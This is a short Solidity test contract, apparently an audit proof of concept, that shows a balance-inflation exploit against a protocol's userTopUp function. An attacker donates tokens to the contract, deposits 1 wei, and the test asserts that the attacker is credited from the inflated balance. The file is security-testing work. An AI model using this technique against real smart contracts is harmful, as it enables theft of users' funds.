// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_9119_L05_r3 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_extra_approval", 1);

        // Owner configures payment token and agent-creation cost
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);

        address attacker = address(0xA77AC);
        _attacker(attacker);
        _protocol(address(blueprint));

        // Attacker seeds a small amount and donates a large amount to inflate contract balance
        mockToken.mint(attacker, 1000e18 + 1);
        vm.startPrank(attacker);
        mockToken.transfer(address(blueprint), 1000e18);
        mockToken.approve(address(blueprint), 1);
        blueprint.userTopUp(address(mockToken), 1);
        vm.stopPrank();

        // Claim: userTopUpMp should be credited from the inflated contract balance
        uint256 credited = blueprint.userTopUpMp(attacker, address(mockToken));
        assertGt(credited, 1, "userTopUpMp not inflated from contract balance");
    }
}
